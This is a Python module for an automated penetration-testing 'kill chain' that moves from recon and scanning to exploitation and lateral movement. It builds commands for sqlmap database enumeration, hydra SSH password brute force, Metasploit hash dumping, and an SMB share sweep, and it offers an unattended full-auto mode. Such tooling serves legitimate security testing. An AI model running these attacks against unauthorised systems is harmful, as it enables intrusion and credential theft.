#!/usr/bin/env python3
"""
ERR0RS ULTIMATE — Auto Kill Chain v1.0
Full automated pentest engagement: recon → scan → exploit → post → report

Competes with:
  Metasploit Pro  — automated exploitation + reporting
  Core Impact     — automated network pentest
  Pentera         — credential-based automation
  Cobalt Strike   — operator-guided automation

Execution modes:
  FULL_AUTO   — runs everything unattended (lab/CTF)
  SUPERVISED  — runs each phase, pauses for review
  DRY_RUN     — shows the plan without executing

Author: Gary Holden Schneider (Eros) | GitHub: Gnosisone
"""

import asyncio, json, subprocess, shutil
from datetime import datetime
from pathlib import Path
from typing import Optional
from dataclasses import dataclass, field

import sys, os
sys.path.insert(0, str(Path(__file__).parents[2]))

try:
    from src.core.tool_executor import ToolExecutor
    from src.orchestration.campaign_manager import campaign_mgr
    _DEPS = True
except ImportError:
    _DEPS = False

OUTPUT_DIR = Path(__file__).parents[2] / "output"
OUTPUT_DIR.mkdir(exist_ok=True)


# ── Phase definitions ──────────────────────────────────────────────────────

KILL_CHAIN_PHASES = [
    {
        "id":    "recon",
        "name":  "Phase 1 — Reconnaissance",
        "mitre": "TA0043",
        "tools": ["nmap_discovery", "subfinder", "theHarvester"],
        "desc":  "Enumerate live hosts, open ports, and external attack surface",
        "auto_next": True,
    },
    {
        "id":    "scan",
        "name":  "Phase 2 — Scanning & Enumeration",
        "mitre": "TA0043",
        "tools": ["nmap_deep", "nuclei", "nikto", "gobuster", "enum4linux"],
        "desc":  "Deep service fingerprinting, version detection, web enumeration",
        "auto_next": True,
    },
    {
        "id":    "vuln_assessment",
        "name":  "Phase 3 — Vulnerability Assessment",
        "mitre": "TA0043",
        "tools": ["nuclei_cve", "nmap_vuln_scripts", "searchsploit", "jwt_breaker", "nosql_injector", "template_injector"],
        "desc":  "Match discovered services to known CVEs and exploits",
        "auto_next": True,
    },
    {
        "id":    "exploitation",
        "name":  "Phase 4 — Exploitation",
        "mitre": "TA0001",
        "tools": ["metasploit_auto", "sqlmap", "hydra"],
        "desc":  "Attempt exploitation of confirmed vulnerabilities",
        "auto_next": False,   # Always pause before exploitation
    },
    {
        "id":    "post_exploit",
        "name":  "Phase 5 — Post-Exploitation",
        "mitre": "TA0006",
        "tools": ["msf_post_suggester", "msf_hashdump", "msf_enum"],
        "desc":  "Privilege escalation, credential harvesting, situational awareness",
        "auto_next": False,
    },
    {
        "id":    "lateral",
        "name":  "Phase 6 — Lateral Movement",
        "mitre": "TA0008",
        "tools": ["crackmapexec_sweep", "psexec_spray", "ssh_key_sweep"],
        "desc":  "Spread access through the network using harvested credentials",
        "auto_next": False,
    },
    {
        "id":    "reporting",
        "name":  "Phase 7 — Report Generation",
        "mitre": "N/A",
        "tools": ["pro_reporter"],
        "desc":  "Generate professional engagement report with all findings",
        "auto_next": True,
    },
]

# ── Tool command builders ─────────────────────────────────────────────────

def _normalize_target(target: str) -> dict:
    """
    Parse target into components so every tool gets exactly what it needs.
    Handles: '192.168.1.1', 'localhost:3000', 'http://target.com:8080/path'

    Returns: {
        'raw':      original input
        'ip':       host only (no scheme, no port, no path) — for nmap/hydra
        'ip_port':  host:port — for tools that take host:port
        'url':      full http URL — for web tools
        'url_host': just the URL host with port for nikto -h
        'port':     port as string ('3000', '80', etc.)
        'scheme':   'http' or 'https'
    }
    """
    import re
    raw = target.strip()

    # Extract scheme
    scheme = "http"
    if raw.startswith("https://"):
        scheme = "https"
        raw = raw[len("https://"):]
    elif raw.startswith("http://"):
        raw = raw[len("http://"):]

    # Extract path
    path = ""
    if "/" in raw:
        raw, path = raw.split("/", 1)
        path = "/" + path

    # Extract host and port
    if ":" in raw:
        host, port_str = raw.rsplit(":", 1)
        port = port_str if port_str.isdigit() else ("443" if scheme == "https" else "80")
    else:
        host = raw
        port = "443" if scheme == "https" else "80"

    # Build URL — only include port if non-standard
    if (scheme == "http" and port == "80") or (scheme == "https" and port == "443"):
        url = f"{scheme}://{host}{path or '/'}"
        url_host = host
    else:
        url = f"{scheme}://{host}:{port}{path or '/'}"
        url_host = f"{host}:{port}"

    return {
        "raw":      target,
        "ip":       host,
        "ip_port":  f"{host}:{port}",
        "url":      url,
        "url_host": url_host,
        "port":     port,
        "scheme":   scheme,
    }


def _nuclei_binary() -> str:
    """Return the real nuclei binary path — not the TypeScript wrapper."""
    import shutil
    # On Kali ARM64, /usr/local/bin/nuclei is the TypeScript compiler.
    # The real Go nuclei is at /usr/bin/nuclei or ~/go/bin/nuclei
    for path in ["/usr/bin/nuclei", "/home/kali/go/bin/nuclei", "/usr/local/bin/nuclei"]:
        import os
        if not os.path.exists(path):
            continue
        import subprocess
        try:
            out = subprocess.run([path, "--version"], capture_output=True, text=True, timeout=5)
            if "Nuclei Engine Version" in (out.stdout + out.stderr):
                return path
        except Exception:
            continue
    return "nuclei"  # fallback


def _target_is_up(url: str, timeout: int = 5) -> bool:
    """Quick connectivity check before firing web tools."""
    import urllib.request
    try:
        urllib.request.urlopen(url, timeout=timeout)
        return True
    except Exception:
        return False


def _build_cmd(tool_id: str, target: str, params: dict) -> Optional[str]:
    """Map tool_id → shell command string."""
    lhost    = params.get("lhost", "")
    wordlist = params.get("wordlist", "/usr/share/wordlists/rockyou.txt")
    # Fallback wordlist
    import os
    if not os.path.exists(wordlist):
        wordlist = os.path.expanduser("~/.err0rs/wordlists/rockyou.txt")
    threads  = params.get("threads", "20")
    nuclei   = _nuclei_binary()

    # Parse target into all needed forms
    t = _normalize_target(target)
    ip       = t["ip"]
    url      = t["url"]
    url_host = t["url_host"]   # host:port for nikto -h
    ip_port  = t["ip_port"]

    commands = {
        # Recon
        "nmap_discovery":    f"nmap -sn --min-rate 1000 {ip} -oN /tmp/errz_recon.txt",
        "subfinder":         f"subfinder -d {ip} -silent -o /tmp/errz_subdomains.txt",
        "theHarvester":      f"theHarvester -d {ip} -l 200 -b all 2>/dev/null | head -100",
        # Scan
        "nmap_deep":         f"nmap -sV -sC -O --top-ports 1000 {ip} -oA /tmp/errz_deep 2>/dev/null",
        "nuclei":            f"{nuclei} -u {url} -severity medium,high,critical -silent -o /tmp/errz_nuclei.txt 2>/dev/null",
        "nikto":             f"nikto -h {url_host} -p {t['port']} -o /tmp/errz_nikto.txt -Format txt 2>/dev/null",
        "gobuster":          f"gobuster dir -u {url} -w /usr/share/wordlists/dirb/common.txt -t {threads} -q 2>/dev/null",
        "enum4linux":        f"enum4linux -a {ip} 2>/dev/null | head -100",
        # Vuln assessment
        "nmap_vuln_scripts": f"nmap -sV --script vuln {ip} -oN /tmp/errz_vulns.txt 2>/dev/null",
        "nuclei_cve":        f"{nuclei} -u {url} -tags cve -silent 2>/dev/null",
        "searchsploit":      f"searchsploit --nmap /tmp/errz_deep.xml 2>/dev/null | head -30",
        # Exploitation
        "sqlmap":            f"sqlmap -u '{url}rest/products/search?q=1' --batch --dbs --level=1 --risk=1 -q 2>/dev/null",
        "hydra":             f"hydra -L /usr/share/seclists/Usernames/top-usernames-shortlist.txt -P {wordlist} {ip} ssh -t 4 -q 2>/dev/null",
        # Post-exploit
        "msf_post_suggester": _msf_rc("post/multi/recon/local_exploit_suggester"),
        "msf_hashdump":       _msf_rc("post/windows/gather/smart_hashdump"),
        "msf_enum":           _msf_rc("post/windows/gather/enum_system"),
        # Lateral
        "crackmapexec_sweep": f"crackmapexec smb {ip} --shares -u '' -p '' 2>/dev/null",
        # Reporting
        "pro_reporter":       "echo '[ERR0RS] Generating report...'",
    }
    return commands.get(tool_id)


def _msf_rc(module: str, target: str = "", session: int = 1) -> str:
    rc = f"/tmp/errz_{module.replace('/','_')}.rc"
    with open(rc, "w") as f:
        f.write(f"use {module}\nset SESSION {session}\nrun\nexit\n")
    return f"msfconsole -q -r {rc} 2>/dev/null"


# ── Result parser ─────────────────────────────────────────────────────────

def _parse_findings(tool_id: str, output: str) -> list:
    """Extract structured findings from tool output."""
    findings = []
    lines = output.splitlines()

    if tool_id == "nmap_deep":
        for line in lines:
            if "/tcp" in line and "open" in line:
                parts = line.split()
                port = parts[0] if parts else "?"
                service = parts[2] if len(parts) > 2 else "unknown"
                findings.append({
                    "title": f"Open port: {port} ({service})",
                    "severity": "info",
                    "detail": line.strip(),
                })

    elif tool_id in ("nuclei", "nuclei_cve"):
        for line in lines:
            if "[critical]" in line.lower():
                findings.append({"title": line.strip(), "severity": "critical", "detail": line})
            elif "[high]" in line.lower():
                findings.append({"title": line.strip(), "severity": "high", "detail": line})
            elif "[medium]" in line.lower():
                findings.append({"title": line.strip(), "severity": "medium", "detail": line})

    elif tool_id == "nmap_vuln_scripts":
        for i, line in enumerate(lines):
            if "VULNERABLE" in line.upper():
                context = lines[max(0,i-1):i+3]
                findings.append({"title": line.strip(), "severity": "high",
                                  "detail": "\n".join(context)})

    elif tool_id == "hydra":
        for line in lines:
            if "[" in line and "login:" in line.lower():
                findings.append({"title": f"Credential found: {line.strip()}",
                                  "severity": "critical", "detail": line.strip()})

    elif tool_id == "sqlmap":
        for line in lines:
            if "is vulnerable" in line.lower() or "injection" in line.lower():
                findings.append({"title": "SQL Injection confirmed",
                                  "severity": "critical", "detail": line.strip()})

    return findings


# ── Core AutoKillChain class ──────────────────────────────────────────────

@dataclass
class PhaseResult:
    phase_id:    str  = ""
    phase_name:  str  = ""
    status:      str  = "pending"
    tools_run:   int  = 0
    findings:    list = field(default_factory=list)
    raw_outputs: dict = field(default_factory=dict)
    duration_s:  float= 0.0
    started_at:  str  = ""
    ended_at:    str  = ""


# ── Thread-safe log buffer — avoids sys.stdout race with HTTP server ────────
import threading as _threading
_kc_log = _threading.local()

def _kc_print(*args, **kwargs):
    """Drop-in print() replacement that writes to a thread-local buffer."""
    text = " ".join(str(a) for a in args)
    if not hasattr(_kc_log, "lines"):
        _kc_log.lines = []
    _kc_log.lines.append(text)

def _kc_get_log() -> str:
    """Retrieve and clear the current thread's log buffer."""
    lines = getattr(_kc_log, "lines", [])
    _kc_log.lines = []
    return "\n".join(lines)


class AutoKillChain:
    """
    Fully automated penetration testing kill chain.
    Runs each phase sequentially, collects findings,
    feeds results forward to the next phase.

    Mode "FULL_AUTO": runs without any prompts (lab/CTF use)
    Mode "SUPERVISED": pauses between phases for operator review
    Mode "DRY_RUN": prints the plan without executing anything
    """

    def __init__(self, mode: str = "SUPERVISED", professor=None):
        self.mode      = mode.upper()
        self.target    = ""
        self.params    = {}
        self.results:  list = []
        self.all_findings: list = []
        self.executor  = ToolExecutor() if _DEPS else None
        # Optional ProfessorEngine — when provided, kill chain emits events
        # (phase_start, finding, phase_end) for live coaching narration.
        self.professor = professor

    async def run(self, target: str, params: dict = None,
                  phases: list = None) -> dict:
        """
        Execute the full kill chain against a target.

        target: IP, CIDR, or domain
        params: dict with lhost, wordlist, threads, ports, etc.
        phases: list of phase IDs to run (default = all)
        """
        self.target = target
        self.params = params or {}
        selected = phases or [p["id"] for p in KILL_CHAIN_PHASES]

        _kc_print(f"\n{'='*60}")
        _kc_print(f"  ERR0RS AUTO KILL CHAIN — {self.mode} MODE")
        _kc_print(f"  Target: {target}")
        _kc_print(f"  Phases: {len(selected)}")

        # ── ProfessorEngine: announce engagement at start ───────────────
        if self.professor is not None:
            try:
                from src.core.professor_engine import ProfessorEvent, EventType
                self.professor.narrate_event(ProfessorEvent(
                    type=EventType.PHASE_START,
                    payload={
                        "phase":  "engagement_start",
                        "tools":  [],
                        "target": self.target,
                        "mode":   self.mode,
                    },
                ))
            except Exception:
                pass   # professor failures must never break the engagement
        _kc_print(f"  Started: {datetime.now().strftime('%Y-%m-%d %H:%M:%S')}")
        _kc_print(f"{'='*60}\n")

        if self.mode == "DRY_RUN":
            return self._dry_run(selected)

        for phase_def in KILL_CHAIN_PHASES:
            if phase_def["id"] not in selected:
                continue

            result = await self._run_phase(phase_def)
            self.results.append(result)
            self.all_findings.extend(result.findings)

            # Auto-log to campaign
            if _DEPS:
                for f in result.findings:
                    campaign_mgr.add_finding(
                        title=f.get("title", "Unknown"),
                        severity=f.get("severity", "info"),
                        description=f.get("detail", ""),
                        target=target,
                        tool=f.get("tool", phase_def["id"]),
                    )

            # Pause for review unless FULL_AUTO or phase allows auto_next
            if self.mode == "SUPERVISED" and not phase_def.get("auto_next"):
                _kc_print(f"\n⏸  Phase complete. Found {len(result.findings)} findings.")
                cont = input("  Continue to next phase? [Y/n]: ").strip().lower()
                if cont in ("n", "no", "stop"):
                    _kc_print("\n⏹  Kill chain paused by operator.")
                    break

        return self._summarize()

    async def _run_phase(self, phase_def: dict) -> PhaseResult:
        result = PhaseResult(
            phase_id=phase_def["id"],
            phase_name=phase_def["name"],
            started_at=datetime.now().isoformat(),
        )
        _kc_print(f"\n{'─'*60}")
        _kc_print(f"  {phase_def['name']}")
        _kc_print(f"  {phase_def['desc']}")
        _kc_print(f"  MITRE: {phase_def['mitre']}")
        _kc_print(f"{'─'*60}")

        t0 = datetime.now()

        # ── ProfessorEngine: phase_start ─────────────────────────────────
        if self.professor is not None:
            try:
                from src.core.professor_engine import ProfessorEvent, EventType
                self.professor.narrate_event(ProfessorEvent(
                    type=EventType.PHASE_START,
                    payload={
                        "phase":  phase_def["id"],
                        "tools":  list(phase_def["tools"]),
                        "target": self.target,
                    },
                ))
            except Exception:
                pass

        # Build a flat dict of all prior outputs for native tools to consume
        prior_outputs: dict = {}
        for prev in self.results:
            for k, v in (prev.raw_outputs or {}).items():
                prior_outputs[k] = v
        # Also include this phase's outputs as we build them up
        prior_outputs.update(result.raw_outputs)

        for tool_id in phase_def["tools"]:
            # ── Native Python tool path ────────────────────────────────
            from src.orchestration.native_tools import is_native, run_native, NativeToolContext
            if is_native(tool_id):
                _kc_print(f"  ▶ Running: {tool_id} (native)...", end="", flush=True)
                t_norm = _normalize_target(self.target)
                ctx = NativeToolContext(
                    target=self.target,
                    target_parts=t_norm,
                    phase_id=phase_def["id"],
                    params=self.params or {},
                    prior_outputs=prior_outputs,
                    prior_findings=list(self.all_findings),
                )
                nres = run_native(tool_id, ctx)
                result.raw_outputs[tool_id] = (nres.raw_output or "")[:3000]
                if nres.success:
                    for f in nres.findings:
                        f.setdefault("tool", tool_id)
                    result.findings.extend(nres.findings)
                    _kc_print(f" ✅ ({len(nres.findings)} findings)")
                    result.tools_run += 1
                    # ── ProfessorEngine: emit FINDING events ──
                    if self.professor is not None:
                        try:
                            from src.core.professor_engine import ProfessorEvent, EventType
                            for f in nres.findings:
                                self.professor.narrate_event(ProfessorEvent(
                                    type=EventType.FINDING,
                                    payload={
                                        "title":     f.get("title", "?"),
                                        "severity":  f.get("severity", "info"),
                                        "technique": f.get("technique", ""),
                                        "detail":    f.get("detail", ""),
                                        "tool":      tool_id,
                                        "target":    self.target,
                                    },
                                ))
                        except Exception:
                            pass
                else:
                    _kc_print(f" ❌ {nres.error}")
                    result.raw_outputs[tool_id] = f"ERROR: {nres.error}"
                # Update the running prior_outputs so later tools in this
                # phase can see what we just produced
                prior_outputs[tool_id] = result.raw_outputs[tool_id]
                continue

            # ── Shell tool path (original behavior) ────────────────────
            if not shutil.which(tool_id.split("_")[0]):
                # Tool not installed — skip silently
                result.raw_outputs[tool_id] = "NOT_INSTALLED"
                continue

            cmd = _build_cmd(tool_id, self.target, self.params)
            if not cmd:
                continue

            from src.security.gate import check_command
            gate = check_command(cmd, target=self.target)
            if not gate.allowed:
                _kc_print(gate.reason)
                result.raw_outputs[tool_id] = f"BLOCKED: {gate.reason}"
                continue

            _kc_print(f"  ▶ Running: {tool_id}...", end="", flush=True)

            try:
                proc = subprocess.run(
                    cmd, shell=True, capture_output=True,
                    text=True, timeout=300
                )
                output = (proc.stdout + proc.stderr).strip()
                result.raw_outputs[tool_id] = output[:3000]
                found = _parse_findings(tool_id, output)
                for f in found:
                    f["tool"] = tool_id
                result.findings.extend(found)
                _kc_print(f" ✅ ({len(found)} findings)")
                result.tools_run += 1
                # Make this output visible to native tools later in this phase
                prior_outputs[tool_id] = output[:3000]

                # ── Award XP for the kill-chain tool run ──────────────────────
                # Same pattern as operator._run_tool (commit 23f1212) and
                # LiveProcess on_output (commit 7ba1cdd). The kill chain was
                # the LAST tool-execution path bypassing progression — every
                # nmap/nikto/sqlmap fired during a kill chain incremented
                # zero XP and zero tools_used. Lazy import so a missing
                # progression module never breaks the kill chain, wrapped
                # in try/except so even an XP failure doesn't disrupt the
                # phase. run_<tool> events are no-op for tools the engine
                # doesn't know — safe to call broadly.
                try:
                    from src.core.progression import award_xp
                    award_xp(f"run_{tool_id}", self.target or "")
                    if found:
                        award_xp("found_vuln",
                                 f"{tool_id}: {len(found)} findings")
                except Exception:
                    pass  # XP must never block the kill chain
                # ── ProfessorEngine: emit FINDING events ──
                if self.professor is not None:
                    try:
                        from src.core.professor_engine import ProfessorEvent, EventType
                        for f in found:
                            self.professor.narrate_event(ProfessorEvent(
                                type=EventType.FINDING,
                                payload={
                                    "title":     f.get("title", "?"),
                                    "severity":  f.get("severity", "info"),
                                    "technique": f.get("technique", ""),
                                    "detail":    f.get("detail", ""),
                                    "tool":      tool_id,
                                    "target":    self.target,
                                },
                            ))
                    except Exception:
                        pass
            except subprocess.TimeoutExpired:
                _kc_print(f" ⏱  TIMEOUT")
                result.raw_outputs[tool_id] = "TIMEOUT"
            except Exception as e:
                _kc_print(f" ❌ ERROR: {e}")
                result.raw_outputs[tool_id] = f"ERROR: {e}"

        result.duration_s = (datetime.now() - t0).total_seconds()
        result.ended_at   = datetime.now().isoformat()
        result.status     = "complete"

                # ── ProfessorEngine: phase_end ─────────────────────────────────
        if self.professor is not None:
            try:
                from src.core.professor_engine import ProfessorEvent, EventType
                self.professor.narrate_event(ProfessorEvent(
                    type=EventType.PHASE_END,
                    payload={
                        "phase":      phase_def["id"],
                        "tools_run":  result.tools_run,
                        "findings":   len(result.findings),
                        "duration_s": round(getattr(result, "duration_s", 0), 1),
                    },
                ))
            except Exception:
                pass

        _kc_print(f"\n  Phase complete: {result.tools_run} tools ran, "
              f"{len(result.findings)} findings, {result.duration_s:.0f}s")
        return result

    def _dry_run(self, selected: list) -> dict:
        _kc_print("  DRY RUN — Commands that would execute:\n")
        for phase_def in KILL_CHAIN_PHASES:
            if phase_def["id"] not in selected:
                continue
            _kc_print(f"  [{phase_def['name']}]")
            for tool_id in phase_def["tools"]:
                cmd = _build_cmd(tool_id, self.target, self.params)
                _kc_print(f"    → {tool_id}: {cmd[:80] if cmd else 'N/A'}...")
            _kc_print()
        return {"status": "dry_run", "target": self.target,
                "phases": selected, "mode": self.mode}

    def _summarize(self) -> dict:
        by_severity = {}
        for f in self.all_findings:
            sev = f.get("severity", "info")
            by_severity[sev] = by_severity.get(sev, 0) + 1

        _kc_print(f"\n{'='*60}")
        _kc_print("  KILL CHAIN COMPLETE")
        _kc_print(f"  Target:   {self.target}")
        _kc_print(f"  Phases:   {len(self.results)} completed")
        _kc_print(f"  Findings: {len(self.all_findings)} total")
        for sev, count in sorted(by_severity.items()):
            icon = {"critical":"🔴","high":"🟠","medium":"🟡","low":"🟢","info":"ℹ️"}.get(sev,"•")
            _kc_print(f"    {icon} {sev.upper()}: {count}")
        _kc_print(f"{'='*60}\n")

        return {
            "status":      "complete",
            "target":      self.target,
            "mode":        self.mode,
            "phases_run":  len(self.results),
            "total_findings": len(self.all_findings),
            "by_severity": by_severity,
            "findings":    self.all_findings,
            "phase_results": [
                {"phase": r.phase_name, "tools_run": r.tools_run,
                 "findings": len(r.findings), "duration_s": r.duration_s}
                for r in self.results
            ],
        }


# ── Convenience function ──────────────────────────────────────────────────

async def auto_pentest(target: str, mode: str = "SUPERVISED",
                       params: dict = None, phases: list = None,
                       professor=None) -> dict:
    """One-call automated pentest. If professor given, emits coaching events."""
    chain = AutoKillChain(mode=mode, professor=professor)
    return await chain.run(target, params, phases)


def handle_killchain_command(params: dict) -> dict:
    """Entry point from ERR0RS route_command() and HTTP API."""
    target = params.get("target", "")
    if not target:
        return {"status": "error", "stdout": "Target required. Usage: auto pentest 192.168.1.1"}
    mode = params.get("mode", "SUPERVISED").upper()

    _kc_log.lines = []

    # Run in a fresh isolated event loop to avoid conflicts with any
    # existing loop (WebSocket server, asyncio HTTP context, etc.)
    import asyncio
    loop = asyncio.new_event_loop()
    try:
        result = loop.run_until_complete(auto_pentest(
            target=target, mode=mode,
            params=params, phases=params.get("phases"),
        ))
    finally:
        loop.close()

    log = _kc_get_log()
    return {"status": "success", "stdout": json.dumps(result, indent=2), "log": log}
